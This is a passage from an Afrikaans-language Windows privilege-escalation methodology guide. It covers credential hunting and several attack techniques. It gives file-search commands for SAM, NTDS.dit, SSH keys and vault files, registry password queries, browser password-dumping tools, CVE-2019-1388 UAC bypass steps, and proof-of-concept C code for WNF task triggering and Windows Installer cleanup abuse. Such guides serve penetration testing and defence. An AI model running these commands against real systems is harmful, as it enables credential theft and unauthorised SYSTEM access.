dir /s/b /A:-D RDCMan.settings == *.rdg == *_history* == httpd.conf == .htpasswd == .gitconfig == .git-credentials == Dockerfile == docker-compose.yml == access_tokens.db == accessTokens.json == azureProfile.json == appcmd.exe == scclient.exe == *.gpg$ == *.pgp$ == *config*.php == elasticsearch.y*ml == kibana.y*ml == *.p12$ == *.cer$ == known_hosts == *id_rsa* == *id_dsa* == *.ovpn == tomcat-users.xml == web.config == *.kdbx == *.psafe3 == KeePass.config == Ntds.dit == SAM == SYSTEM == security == software == FreeSSHDservice.ini == sysprep.inf == sysprep.xml == *vnc*.ini == *vnc*.c*nf* == *vnc*.txt == *vnc*.xml == php.ini == https.conf == https-xampp.conf == my.ini == my.cnf == access.log == error.log == server.xml == ConsoleHost_history.txt == pagefile.sys == NetSetup.log == iis6.log == AppEvent.Evt == SecEvent.Evt == default.sav == security.sav == software.sav == system.sav == ntuser.dat == index.dat == bash.exe == wsl.exe 2>nul | findstr /v ".dll"
```

#### <span class="translation-source-anchor" id="search-command-variant-without-the-password-safe-extension"></span>Soekopdragvariant sonder die Password Safe-uitbreiding

```
cd C:\
dir /s/b /A:-D RDCMan.settings == *.rdg == *_history* == httpd.conf == .htpasswd == .gitconfig == .git-credentials == Dockerfile == docker-compose.yml == access_tokens.db == accessTokens.json == azureProfile.json == appcmd.exe == scclient.exe == *.gpg$ == *.pgp$ == *config*.php == elasticsearch.y*ml == kibana.y*ml == *.p12$ == *.cer$ == known_hosts == *id_rsa* == *id_dsa* == *.ovpn == tomcat-users.xml == web.config == *.kdbx == KeePass.config == Ntds.dit == SAM == SYSTEM == security == software == FreeSSHDservice.ini == sysprep.inf == sysprep.xml == *vnc*.ini == *vnc*.c*nf* == *vnc*.txt == *vnc*.xml == php.ini == https.conf == https-xampp.conf == my.ini == my.cnf == access.log == error.log == server.xml == ConsoleHost_history.txt == pagefile.sys == NetSetup.log == iis6.log == AppEvent.Evt == SecEvent.Evt == default.sav == security.sav == software.sav == system.sav == ntuser.dat == index.dat == bash.exe == wsl.exe 2>nul | findstr /v ".dll"
```

```
Get-Childitem –Path C:\ -Include *unattend*,*sysprep* -File -Recurse -ErrorAction SilentlyContinue | where {($_.Name -like "*.xml" -or $_.Name -like "*.txt" -or $_.Name -like "*.ini")}
```

### <span class="translation-source-anchor" id="credentials-in-the-recyclebin"></span>Aanmeldbesonderhede in die Herwinningsblik

Jy moet ook die asblik nagaan om na aanmeldbesonderhede daarin te soek

Gaan toeganklike items in die Herwinningsblik na vir geskrapte rugsteunkopieë en konfigurasie-argiewe, asook lêers waarvan die name uitdruklik na aanmeldbesonderhede verwys. ’n Nuttige `.7z`-, `.zip`- of `.rar`-rugsteunkopie kan maande oud wees en ’n gewone lêernaam hê. Windows stoor die oorspronklike pad en skraptyd in ’n `$I`-rekord en die geskrapte lêer as die gepaarde `$R`-inskrywing; ondersoek die metadata en die huidige identiteit se leestoegang voordat jy ’n argief oopmaak. Sigbaarheid hang af van die volume, gebruikers-SID en lêertoestemmings; ’n leë lys bewys dus nie dat daar geen herwinbare rugsteunkopie bestaan nie. Beskou ’n argiefnaam as ’n kandidaat vir ondersoek, nie as bewys dat dit ’n geldige geheim bevat nie.

’n Toeganklike geskrapte `.pfx` kan ook ’n **leidraad vir kode-ondertekening** wees. As dit ’n toeganklike private sleutel bevat, kan die sleutel ’n gewysigde PowerShell-skrip onderteken; [PowerShell vereis ’n kodeondertekeningsertifikaat met ’n private sleutel](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/set-authenticodesignature), en [AppLocker-uitgewerreëls beoordeel die ondertekenaar se identiteit en die omvang van die reël](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/understanding-the-publisher-rule-condition-in-applocker). Uitvoering oor rekeninge heen vereis dat die huidige identiteit die spesifieke skrip kan wysig, dat ’n effektiewe reël die gevolglike handtekening vir die skrip en teikenrekening aanvaar, en dat ’n geskeduleerde taak of ander verbruiker met hoër voorregte dit werklik uitvoer. ’n `.pfx`-lêernaam, sertifikaatonderwerp of skryfbare skrip bewys op sy eie nie dat die ketting bestaan nie. Gaan metadata, ACL’s, beleid en die geskeduleerde opdrag na voordat jy private-sleutelmateriaal oopmaak of die taak aktiveer.

Gaan ook toeganklike profieldatabasisse van boodskapkliënte, notas en ontvangde lêers na vir leidrade oor aanmeldbesonderhede. ’n BitLocker-hersteluitvoer kan as HTML of TXT gestoor wees, soms binne ’n benoemde rugsteunargief. Sulke materiaal kan toegang bied tot ’n afsonderlike geënkripteerde datavolume wat ouer rugsteune bevat; inspekteer die volume en argief slegs wanneer toegang gemagtig is. As ’n rugsteun `NTDS.dit` bevat, vereis vanlyn domeinaanmeldbesonderhedeherstel ook die ooreenstemmende `SYSTEM`-korf, soos beskryf in die [werkvloei vir rugsteune en bevoorregte groepe](../active-directory-methodology/privileged-groups-and-token-privileges.md). Lêername en ’n geslote volume bewys op hul eie nie dat ’n bruikbare herstelsleutel of domeinrugsteun bestaan nie.

Om wagwoorde wat deur verskeie programme gestoor is te **herstel** , kan jy die volgende gebruik: [http://www.nirsoft.net/password_recovery_tools.html](http://www.nirsoft.net/password_recovery_tools.html)

### <span class="translation-source-anchor" id="inside-the-registry"></span>Binne die register

**Ander moontlike registersleutels met aanmeldbesonderhede**

```bash
reg query "HKCU\Software\ORL\WinVNC3\Password"
reg query "HKLM\SYSTEM\CurrentControlSet\Services\SNMP" /s
reg query "HKCU\Software\TightVNC\Server"
reg query "HKCU\Software\OpenSSH\Agent\Key"
```

[**Onttrek OpenSSH-sleutels uit die register.**](https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent/)

### <span class="translation-source-anchor" id="browsers-history"></span>Blaaiergeskiedenis

Jy moet nagaan of daar databasisse is waarin wagwoorde van **Chrome of Firefox** gestoor word.\
Jy moet nagaan of daar databasisse is waarin wagwoorde van **Chrome, Edge of Firefox** gestoor word.\
Gaan ook die blaaiergeskiedenis, boekmerke en gunstelinge na; moontlik is sommige **wagwoorde daar gestoor** .

Vir die huidige gebruiker se gewone Edge-profiel **Default** is `Login Data` in `%LOCALAPPDATA%\Microsoft\Edge\User Data\Default`, terwyl `Local State` in die ouergids `User Data` is. [Microsoft dokumenteer die verstekprofiel se ligging](https://learn.microsoft.com/en-us/deployedge/edge-learnmore-create-user-directory-vars); ’n ander profiel of ’n `UserDataDir`-beleid kan dit verskuif. Die teenwoordigheid van lêers is bloot ’n leidraad oor ’n aanmeldbesonderhedewinkel: bevestig dat die lêers leesbaar is, dat die betrokke gebruiker se DPAPI-konteks of ander gemagtigde sleutelmateriaal beskikbaar is, en of ’n gestoorde aanmelding aan ’n rekening met hoër voorregte behoort. ’n Blote padopsporing hoef nie die databasis oop te maak of gedekripteerde wagwoorde te vertoon nie.

Vir Firefox [dokumenteer Mozilla](https://support.mozilla.org/en-US/kb/recovering-important-data-from-an-old-profile) dat ’n profiel se `key4.db` en `logins.json` die ooreenstemmende sleutel- en geënkripteerde-aanmeldlêers is. Hul teenwoordigheid is bloot ’n leidraad: kyk of albei lêers leesbaar is, of gestoorde inskrywings bestaan, en of ’n Primêre wagwoord die sleutel beskerm voordat jy aflei dat die aanmeldbesonderhede bruikbaar is. As ’n herstelde aanmeldbesonderheid aan ’n domeinrekening behoort, gaan daardie rekening se effektiewe groepbeheerregte en die groep se [LAPS-regte om wagwoorde te lees of te dekripteer](../active-directory-methodology/laps.md) afsonderlik na; blaaierartefakte alleen bevestig nie ’n administrateurroete nie.

Gereedskap om wagwoorde uit blaaiers te onttrek:

- Mimikatz: `dpapi::chrome`
- [**SharpWeb**](https://github.com/djhohnstein/SharpWeb)
- [**SharpChromium**](https://github.com/djhohnstein/SharpChromium)
- [**SharpDPAPI**](https://github.com/GhostPack/SharpDPAPI)

### <span class="translation-source-anchor" id="com-dll-overwriting"></span>**COM-DLL-oorwriting**

**Component Object Model (COM)** is ’n tegnologie wat in die Windows-bedryfstelsel ingebou is en **kommunikasie** tussen sagtewarekomponente van verskillende tale moontlik maak. Elke COM-komponent word **deur ’n klas-ID (CLSID) geïdentifiseer** , en elke komponent stel funksionaliteit deur een of meer koppelvlakke beskikbaar, wat deur koppelvlak-ID’s (IID’s) geïdentifiseer word.

COM-klasse en -koppelvlakke word onderskeidelik in die register onder **HKEY\CLASSES\ROOT\CLSID** en **HKEY\CLASSES\ROOT\Interface** gedefinieer. Hierdie register word geskep deur **HKEY\LOCAL\MACHINE\Software\Classes** + **HKEY\CURRENT\USER\Software\Classes** saam te voeg = **HKEY\CLASSES\ROOT.**

Binne die CLSID’s van hierdie register vind jy die subregister **InProcServer32** , wat ’n **verstekwaarde** bevat wat na ’n **DLL** verwys, en ’n waarde genaamd **ThreadingModel** wat **Apartment** (enkelryg), **Free** (meer-ryg), **Both** (enkel- of meer-ryg) of **Neutral** (rygneutraal) kan wees.

![Blaaiergeskiedenis - COM-DLL-oorwriting: Binne die CLSID’s van hierdie register vind jy die subregister InProcServer32, wat ’n verstekwaarde bevat wat na ’n DLL verwys en ’n waarde...](<../../images/image (729).png>)

Basies, as jy enige van die **DLL’s wat uitgevoer gaan word, kan oorskryf** , kan jy **voorregte eskaleer** as daardie DLL deur ’n ander gebruiker uitgevoer gaan word.

Lees hier hoe aanvallers COM-kaping as ’n volhardingsmeganisme gebruik:


{{#ref}}
com-hijacking.md
{{#endref}}

### <span class="translation-source-anchor" id="generic-password-search-in-files-and-registry"></span>**Soek na algemene wagwoorde in lêers en die register**

**Soek na lêerinhoud**

```bash
cd C:\ & findstr /SI /M "password" *.xml *.ini *.txt
findstr /si password *.xml *.ini *.txt *.config
findstr /spin "password" *.*
```

**Soek na ’n lêer met ’n spesifieke lêernaam**

```bash
dir /S /B *pass*.txt == *pass*.xml == *pass*.ini == *cred* == *vnc* == *.config*
where /R C:\ user.txt
where /R C:\ *.ini
```

**Soek in die register na sleutelname en wagwoorde**

```bash
REG QUERY HKLM /F "password" /t REG_SZ /S /K
REG QUERY HKCU /F "password" /t REG_SZ /S /K
REG QUERY HKLM /F "password" /t REG_SZ /S /d
REG QUERY HKCU /F "password" /t REG_SZ /S /d
```

### <span class="translation-source-anchor" id="tools-that-search-for-passwords"></span>Gereedskap wat na wagwoorde soek

[**MSF-Credentials-inprop**](https://github.com/carlospolop/MSF-Credentials) **is ’n msf** -inprop wat ek geskep het om **outomaties elke Metasploit-POST-module uit te voer wat na aanmeldbewyse** op die slagoffer soek.\
[**Winpeas**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) soek outomaties na al die lêers wat wagwoorde bevat waarna hierdie bladsy verwys.\
[**Lazagne**](https://github.com/AlessandroZ/LaZagne) is nog ’n uitstekende hulpmiddel om wagwoorde uit ’n stelsel te onttrek.

Die hulpmiddel [**SessionGopher**](https://github.com/Arvanaghi/SessionGopher) soek na **sessies**, **gebruikersname** en **wagwoorde** vir verskeie hulpmiddels wat hierdie data in gewone teks stoor (PuTTY, WinSCP, FileZilla, SuperPuTTY en RDP)

```bash
Import-Module path\to\SessionGopher.ps1;
Invoke-SessionGopher -Thorough
Invoke-SessionGopher -AllDomain -o
Invoke-SessionGopher -AllDomain -u domain.com\adm-arvanaghi -p s3cr3tP@ss
```

## <span class="translation-source-anchor" id="leaked-handlers"></span>Uitgelekte hanteerders

Stel jou voor dat **'n proses wat as SYSTEM loop, 'n nuwe proses oopmaak** (`OpenProcess()`) met **volle toegang**. Dieselfde proses **skep ook 'n nuwe proses** (`CreateProcess()`) **met lae voorregte, maar dit erf al die oop handvatsels van die hoofproses**.\
As jy dan **volle toegang tot die proses met lae voorregte het**, kan jy die **oop handvatsel na die geskepte proses met hoë voorregte** wat met `OpenProcess()` geskep is, gryp en **shellcode inspuit**.\
[Lees hierdie voorbeeld vir meer inligting oor **hoe om hierdie kwesbaarheid op te spoor en uit te buit**.](leaked-handle-exploitation.md)\
[Lees hierdie **ander plasing vir 'n vollediger verduideliking van hoe om meer oop proses- en draadhanteerders wat met verskillende toestemmingsvlakke geërf is, te toets en te misbruik (nie net volle toegang nie)**](http://dronesec.pw/blog/2019/08/22/exploiting-leaked-process-and-thread-handles/).

## <span class="translation-source-anchor" id="named-pipe-client-impersonation"></span>Kliëntnabootsing van benoemde pype

Gedeelde geheuesegmente, waarna as **pype** verwys word, maak proseskommunikasie en data-oordrag moontlik.

Windows bied 'n funksie genaamd **Named Pipes**, waarmee onverwante prosesse data kan deel, selfs oor verskillende netwerke. Dit lyk soos 'n kliënt-/bedienerargitektuur, met rolle wat as **benoemde-pypbediener** en **benoemde-pypkliënt** gedefinieer word.

Wanneer 'n **kliënt** data deur 'n pyp stuur, kan die **bediener** wat die pyp opgestel het, die **identiteit aanneem** van die **kliënt**, mits dit die nodige **SeImpersonate** -regte het. As jy 'n **proses met hoë voorregte** identifiseer wat kommunikeer via 'n pyp wat jy kan naboots, kry jy die geleentheid om **hoër voorregte te verkry** deur die identiteit van daardie proses aan te neem wanneer dit met die pyp wat jy opgestel het, kommunikeer. Nuttige gidse met instruksies oor hoe om so 'n aanval uit te voer, is [**hier**](named-pipe-client-impersonation.md) en [**hier**](#from-high-integrity-to-system) beskikbaar.

Die volgende hulpmiddel laat jou ook toe om **'n benoemde-pypkommunikasie met 'n hulpmiddel soos Burp te onderskep:** [**https://github.com/gabriel-sztejnworcel/pipe-intercept**](https://github.com/gabriel-sztejnworcel/pipe-intercept) **en hierdie hulpmiddel laat jou toe om al die pype te lys en te sien om voorregte-eskalasie te vind** [**https://github.com/cyberark/PipeViewer**](https://github.com/cyberark/PipeViewer)

## <span class="translation-source-anchor" id="telephony-tapsrv-remote-dword-write-to-rce"></span>Telephony tapsrv-afgeleë DWORD-skryfaksie na RCE

Die Telephony-diens (TapiSrv) in bedienermodus stel `\\pipe\\tapsrv` (MS-TRP) beskikbaar. 'n Afgeleë, geverifieerde kliënt kan die asynchrone gebeurtenispad wat op mailslots gebaseer is, misbruik om `ClientAttach` te verander in 'n arbitrêre **skryfaksie van 4 grepe** na enige bestaande lêer waarop `NETWORK SERVICE` kan skryf. Daarna kan die kliënt Telephony-administrateurregte verkry en 'n arbitrêre DLL as die diens laai. Die volledige proses:

- `ClientAttach` met `pszDomainUser` ingestel op 'n bestaande skryfbare pad → die diens maak dit oop via `CreateFileW(..., OPEN_EXISTING)` en gebruik dit vir asynchrone gebeurtenisskrywings.
- Elke gebeurtenis skryf die aanvallerbeheerde `InitContext` vanaf `Initialize` na daardie handvatsel. Registreer 'n lynprogram met `LRegisterRequestRecipient` (`Req_Func 61`), aktiveer `TRequestMakeCall` (`Req_Func 121`), haal dit op via `GetAsyncEvents` (`Req_Func 0`), en registreer dan af/sluit af om die deterministiese skryfbewerkings te herhaal.
- Voeg jouself by `[TapiAdministrators]` in `C:\Windows\TAPI\tsec.ini`, koppel weer en roep dan `GetUIDllName` aan met 'n arbitrêre DLL-pad om `TSPI_providerUIIdentify` as `NETWORK SERVICE` uit te voer.

Meer besonderhede:

{{#ref}}
telephony-tapsrv-arbitrary-dword-write-to-rce.md
{{#endref}}

## <span class="translation-source-anchor" id="misc"></span>Diverse

### <span class="translation-source-anchor" id="file-extensions-that-could-execute-stuff-in-windows"></span>Lêeruitbreidings wat dinge in Windows kan uitvoer

Kyk na die bladsy **[https://filesec.io/](https://filesec.io/)**

### <span class="translation-source-anchor" id="protocol-handler--shellexecute-abuse-via-markdown-renderers"></span>Misbruik van protokolhanteerders / ShellExecute via Markdown-weergaweprogramme

Klikbare Markdown-skakels wat na `ShellExecuteExW` aangestuur word, kan gevaarlike URI-hanteerders (`file:`, `ms-appinstaller:` of enige geregistreerde skema) aktiveer en lêers wat deur ’n aanvaller beheer word as die huidige gebruiker uitvoer. Sien:

{{#ref}}
../protocol-handler-shell-execute-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="monitoring-command-lines-for-passwords"></span>**Monitering van opdragreëls vir wagwoorde**

Wanneer jy as ’n gebruiker ’n dop kry, kan daar geskeduleerde take of ander prosesse wees wat **bewyse op die opdragreël deurgee**. Die onderstaande skrip neem elke twee sekondes prosesopdragreëls vas en vergelyk die huidige toestand met die vorige toestand, en lewer enige verskille uit.

```bash
while($true)
{
  $process = Get-WmiObject Win32_Process | Select-Object CommandLine
  Start-Sleep 1
  $process2 = Get-WmiObject Win32_Process | Select-Object CommandLine
  Compare-Object -ReferenceObject $process -DifferenceObject $process2
}
```

## <span class="translation-source-anchor" id="stealing-passwords-from-processes"></span>Wagwoorde uit prosesse steel

## <span class="translation-source-anchor" id="from-low-priv-user-to-ntauthority-system-cve-2019-1388--uac-bypass"></span>Van gebruiker met lae voorregte na NT\AUTHORITY SYSTEM (CVE-2019-1388) / UAC-omseiling

As jy toegang tot die grafiese koppelvlak het (via die konsole of RDP) en UAC geaktiveer is, is dit in sommige weergawes van Microsoft Windows moontlik om ’n terminaal of enige ander proses, soos "NT\AUTHORITY SYSTEM", vanaf ’n gebruiker sonder voorregte te laat loop.

Dit maak dit moontlik om voorregte te eskaleer en UAC terselfdertyd met dieselfde kwesbaarheid te omseil. Daarbenewens hoef niks geïnstalleer te word nie, en die binêre lêer wat tydens die proses gebruik word, is deur Microsoft onderteken en uitgereik.

Sommige van die geaffekteerde stelsels is die volgende:

```
SERVER
======

Windows 2008r2	7601	** link OPENED AS SYSTEM **
Windows 2012r2	9600	** link OPENED AS SYSTEM **
Windows 2016	14393	** link OPENED AS SYSTEM **
Windows 2019	17763	link NOT opened


WORKSTATION
===========

Windows 7 SP1	7601	** link OPENED AS SYSTEM **
Windows 8		9200	** link OPENED AS SYSTEM **
Windows 8.1		9600	** link OPENED AS SYSTEM **
Windows 10 1511	10240	** link OPENED AS SYSTEM **
Windows 10 1607	14393	** link OPENED AS SYSTEM **
Windows 10 1703	15063	link NOT opened
Windows 10 1709	16299	link NOT opened
```

Om hierdie kwesbaarheid uit te buit, moet die volgende stappe uitgevoer word:

```
1) Right click on the HHUPD.EXE file and run it as Administrator.

2) When the UAC prompt appears, select "Show more details".

3) Click "Show publisher certificate information".

4) If the system is vulnerable, when clicking on the "Issued by" URL link, the default web browser may appear.

5) Wait for the site to load completely and select "Save as" to bring up an explorer.exe window.

6) In the address path of the explorer window, enter cmd.exe, powershell.exe or any other interactive process.

7) You now will have an "NT\AUTHORITY SYSTEM" command prompt.

8) Remember to cancel setup and the UAC prompt to return to your desktop.
```

Al die nodige lêers en inligting is in die volgende GitHub-bewaarplek beskikbaar:

https://github.com/jas502n/CVE-2019-1388<sup>[[35]](#references)</sup>

## <span class="translation-source-anchor" id="from-administrator-medium-to-high-integrity-level--uac-bypass"></span>Van Administrator met medium integriteitsvlak na hoë integriteitsvlak / UAC-omseiling

Lees dit om **meer oor integriteitsvlakke te wete te kom**:


{{#ref}}
integrity-levels.md
{{#endref}}

**Lees dan dit om meer oor UAC en UAC-omseilings te wete te kom:**


{{#ref}}
../authentication-credentials-uac-and-efs/uac-user-account-control.md
{{#endref}}

## <span class="translation-source-anchor" id="upload-directory-junctions-into-a-served-root"></span>Laai gidssamvoegings na ’n bediende wortelgids op

’n Toepassing kan ’n voorspelbare subgids vir oplaaie skep, ’n lêernaam wat deur die oproeper verskaf is daarin skryf en dan die lêer verwerk. As ’n gebruiker met lae voorregte daardie subgids kan verwyder en met ’n NTFS-samvoeging kan vervang voordat die skryfaksie aan die bedienerkant plaasvind, kan die skryfaksie die samvoeging volg tot in ’n webbediende gids. ’n Skrip wat daar geplaas word, kan as die webdiensidentiteit loop indien die bediener daardie lêertipe uitvoer. Dit is ’n toepassingspesifieke grens vir arbitrêre skryfaksies; ’n skryfbare oplaai-gids of ’n bestaande samvoeging bewys dit nie op sigself nie.

Kontroleer die presiese padkonstruksie en tydsberekening in die oplaaihanteerder, die gebruiker se effektiewe regte om die subgids te skrap en te skep, die bestemmingsgids se effektiewe ACL’s, of die skrywer herontledingspunte volg, en of die webbediener lêers in daardie bestemming uitvoer. Bevestig die prosesidentiteite van die skrywer en die webbediener afsonderlik. Passiewe inventarisering kan gidstoegangsbeheerlyste en herontledingsmetadata toon, maar dit kan nie die hanteerder se gedrag of ’n toekomstige vervanging met ’n samvoeging vasstel nie. As uitvoering in ’n diensrekening plaasvind, ondersoek die **werklike proses-token** voordat enige afsonderlike roete via tokenvoorregte oorweeg word.

## <span class="translation-source-anchor" id="wnf-triggered-privileged-scheduled-task-cleanup"></span>Opruiming van WNF-geaktiveerde bevoorregte geskeduleerde take

’n Geskeduleerde taak wat handmatige uitvoering weier, kan steeds ’n sneller blootstel wat deur ’n gebruiker sonder voorregte geaktiveer kan word. Wanneer ’n bevoorregte taak geoudit word, voer die XML uit en ondersoek **al** die snellers, sowel as die taak se DACL, hoofentiteit en aksie. In die besonder verwys ’n `WnfStateChangeTrigger` na ’n Windows Notification Facility-toestand (WNF); as daardie beveiligbare toestand die huidige gebruiker toelaat om ’n opdatering te publiseer, kan die gebruiker die taak indirek onder sy opgestelde identiteit begin, ondanks `<AllowStartOnDemand>false</AllowStartOnDemand>`.<sup>[[43]](#references)</sup>

Byvoorbeeld, die Recall-taak `\Microsoft\Windows\WindowsAI\Recall\PolicyConfiguration` het as SYSTEM geloop, opdaterings van ’n standaardgebruiker vir WNF-toestand `7508BCA32C079E41` aanvaar en daarna `%LOCALAPPDATA%\CoreAIPlatform.00\UKP\{GUID}` ondersoek, selfs wanneer Recall gedeaktiveer was.<sup>[[43]](#references)</sup>

```powershell
schtasks /query /tn "<TASK>" /xml > task.xml
Select-String -Path .\task.xml -Pattern 'WnfStateChangeTrigger|StateName|UserId|ClassId|AllowStartOnDemand'
```

Om bereikbaarheid te toets, los `ZwUpdateWnfStateData` op vanuit `ntdll.dll`, dien ’n leë opdatering vir die agtgreep-toestandsnaam in en vergelyk die terugkeerstatus met die taak se laaste-loop-data of Procmon-aktiwiteit. Die volgende vereenvoudigde toetsprogram gebruik die greepvolgorde uit die Recall-taakvoorbeeld; vervang dit met die grepe wat uitgevoer is vir die taak wat getoets word.<sup>[[43]](#references)</sup>

```c
#include <windows.h>
#include <winternl.h>
typedef NTSTATUS (WINAPI *UpdateWnf)(PVOID,PVOID,ULONG,PVOID,PVOID,PVOID,ULONG);
int main(void) {
    unsigned char stateName[8] = {0x75,0x08,0xBC,0xA3,0x2C,0x07,0x9e,0x41};
    HMODULE ntdll = LoadLibraryW(L"ntdll.dll");
    UpdateWnf update = (UpdateWnf)GetProcAddress(ntdll, "ZwUpdateWnfStateData");
    if (!update) return 1;
    return update(stateName, NULL, 0, NULL, NULL, NULL, 0) < 0;
}
```

### <span class="translation-source-anchor" id="turning-recursive-cleanup-into-privileged-deletion"></span>Verander rekursiewe opruiming in bevoorregte uitvee

Die nuttige primitief is nie die sneller alleen nie, maar ’n bevoorregte opruimingsroetine wat ’n gids aanvaar waarvan ’n aanvaller die beheer het. Volg die bewerking van opsomming tot die finale verandering: profiel-/sessie-ontdekking, kinders wat deur jokertekens gekies word, `SHCreateItemFromParsingName` en `IFileOperation::DeleteItem` is sterk aanduidings dat ’n voorheen nagegane padnaam later rekursief deurloop sal word. As afstammelinge nie relatief tot vertroude gids-handvatsels oopgemaak en voor uitvee gevalideer word nie, kan ’n aanvaller die padoplossing tussen opsomming en gebruik verander.<sup>[[43]](#references)</sup>

Kombineer die WNF-sneller met die [oplock-, laspunt- en Object Manager-simboliese skakel-vervanging](#from-folder-contents-delete-to-system-eop) wat hieronder beskryf word: die oplock laat die opruimer wag nadat dit die wettige kind gekies het, terwyl die skryfbare voorouer vervang word, sodat die bevoorregte uitvee ná hervatting via `\RPC Control` na die beskermde teiken opgelos word. In die Recall-ketting het dit gelei tot die SYSTEM-uitvee van `C:\Config.Msi` wat deur die gedokumenteerde MSI-terugdraaitegniek vereis word.<sup>[[31]](#references)[[43]](#references)</sup>

### <span class="translation-source-anchor" id="nested-descendants-bypass-shallow-reparse-point-fixes"></span>Geneste afstammelinge omseil oppervlakkige regstellings vir herontledingspunte

Om slegs die aanvaller-beheerde wortel en sy onmiddellike kind te valideer, beveilig nie ’n rekursiewe uitvee op grond van padname nie. Hou daardie nagegane objekte wettig en skuif die laspunt-/oplock-vervanging na ’n bykomende kind daaronder; `IFileOperation::DeleteItem` bereik uiteindelik die ongevalideerde afstammeling en volg sy nuwe teiken. CVE-2026-20941 is deur presies hierdie soort onvolledige regstelling veroorsaak nadat die eerste Recall-regstelling `UKP` en die GUID-vormige gids gevalideer het, maar die ou rekursiewe uitveehandeling behou het.<sup>[[43]](#references)</sup>

Die veilige patroon is om **elke afstammeling** relatief tot ’n reeds vertroude gidshandvatsel oop te maak, die finale opgeloste pad/objek te verkry en te verifieer, en die uitvee-aanduiding op daardie geverifieerde handvatsel toe te pas. Moenie ’n voorvoegsel valideer en dan terugkeer na rekursiewe uitvee op grond van padname nie. Ondersoek tydens die hersiening van die regstelling ook strukture by die werklike oproeppunt: in hierdie geval het looptydinspeksie van `OBJECT_ATTRIBUTES` by `NtCreateFile` ’n nie-nul `RootDirectory` en ’n relatiewe `{GUID}\\secure_file.lock`-naam getoon, wat misleidende dekompileerder-uitset weerlê het wat ’n tweede `FILE_DELETE_ON_CLOSE`-primitief voorgestel het.<sup>[[43]](#references)</sup>

## <span class="translation-source-anchor" id="from-arbitrary-folder-deletemoverename-to-system-eop"></span>Van arbitrêre gids-uitvee/-skuif/-hernoem na SYSTEM-EoP

Die tegniek wat [**in hierdie blogplasing**](https://www.zerodayinitiative.com/blog/2022/3/16/abusing-arbitrary-file-deletes-to-escalate-privilege-and-other-great-tricks) beskryf word, met ’n uitbuitingskode [**hier beskikbaar**](https://github.com/thezdi/PoC/tree/main/FilesystemEoPs).<sup>[[31]](#references)[[32]](#references)</sup>

Die aanval behels basies die misbruik van Windows Installer se terugrolfunksie om wettige lêers tydens die deïnstallasieproses met kwaadwillige lêers te vervang. Hiervoor moet die aanvaller ’n **kwaadwillige MSI-installeerder** skep wat gebruik sal word om die `C:\Config.Msi`-lêergids te kaap, wat Windows Installer later sal gebruik om terugrollêers te stoor tydens die deïnstallering van ander MSI-pakkette, waar die terugrollêers gewysig sou wees om die kwaadwillige loonvrag te bevat.

### <span class="translation-source-anchor" id="windows-installer-com-cleanup-path-injection-cve-2025-27727"></span>Windows Installer COM-inspuiting van die opruimingspad (CVE-2025-27727)

’n Kliënt met lae voorregte kan die SYSTEM-`msiexec.exe`-diens bereik deur die `CMsiConfigurationManager`-COM-objek (CLSID/IID `{000C101C-0000-0000-C000-000000000046}`). Omgekeerde ingenieurswese het die relevante `IMsiServer`-aanroepe geïdentifiseer as `MsiBeginTransactionW` by vtable-posisie `0xA0`, `SetEEUIDirectoryAndFilter` by `0xC8`, en `CleanupTempPackages` by `0x50`. Hierdie name en posisies is deur omgekeerde ingenieurswese bepaal en kan tussen bouweergawes verskil.<sup>[[41]](#references)</sup>

Vir ’n nie-administrateur boots `SetEEUIDirectoryAndFilter` die oproeper slegs na wanneer dit die verskafte pad met `DELETE`, `FILE_FLAG_BACKUP_SEMANTICS` en `FILE_FLAG_OPEN_REPARSE_POINT` oopmaak. Dit bewys dat die oproeper die gids kan skrap en voorkom dat ’n herontledingspunt gevolg word, maar dit **koppel nie** die nagegane lêervoorwerp aan latere opruiming nie, en bewys ook nie dat Windows Installer dit geskep het nie.<sup>[[41]](#references)</sup>

Ná `MsiBeginTransactionW` skeduleer `SetEEUIDirectoryAndFilter` die pad as ’n vouer, ongeag die oproeper se filterargument. Die diens skryf ’n benoemde `REG_DWORD`-waarde onder `HKLM\Software\Microsoft\Windows\CurrentVersion\Installer\TempPackages`: die waardenaam is die pad wat deur die oproeper beheer word, en data `0x00000002` is die vouervlag. `CleanupTempPackages(NULL, FALSE)` begin dan direk met opruiming. Die verhoogde werkproses tel die registerwaardes op en stuur vouerinskrywings na `FDeleteFolder` vir rekursiewe verwydering, sonder om die pad se herkoms na te gaan. As gewone verwydering misluk, roep die kode ook `LockdownPath` aan, vee lêerkenmerke uit en probeer weer.<sup>[[41]](#references)</sup>

Die minimale oproepvolgorde wat uit `msi.dll` afgelei is, is:<sup>[[41]](#references)</sup>

```c
CreateDirectoryW(L"C:\\Config.Msi", NULL);
HANDLE hDir = CreateFileW(L"C:\\Config.Msi",
    GENERIC_READ | WRITE_DAC | READ_CONTROL | DELETE,
    FILE_SHARE_READ, NULL, OPEN_EXISTING,
    FILE_FLAG_BACKUP_SEMANTICS, NULL);
CMsiConfigurationManager *server = CreateMsiServer();
server->MsiBeginTransactionW(L"PoC", 0, hWnd, &hTransaction);
server->SetEEUIDirectoryAndFilter(L"C:\\Config.Msi", 0);
server->CleanupTempPackages(NULL, FALSE);
```

Die bruikbare primitief is die hergebruik van ’n pad, eerder as ’n herleiding deur ’n aansluitingspunt. Registreer ’n aanvaller-geskepte `C:\Config.Msi`, verwyder dit en laat Windows Installer later dieselfde padnaam met beskermde terugroldata herskep. Opruiming vertrou die verouderde `TempPackages`-naam en skrap die nuwe gids as SYSTEM. Dit omseil die beoogde beperking van `FILE_FLAG_OPEN_REPARSE_POINT` en die versagting van vertroue in herleiding, omdat geen herontledingspunt nodig is nie.<sup>[[41]](#references)</sup>

Hierdie verwyderingsprimitief pas in die terugrolketting hieronder: behou die afsonderlike `Installer\Folders`-rekord, skrap die beskermde `C:\Config.Msi`, skep dit met ’n NULL-DACL weer en behou ’n handvatsel met `WRITE_DAC`-regte voordat die installeerder die DACL verhard. Die vooraf oopgemaakte handvatsel kan ’n permissiewe DACL met `NtSetSecurityObject` herstel, waarna die gegenereerde `.rbs` vervang kan word voordat die terugrol hervat word.<sup>[[41]](#references)</sup>

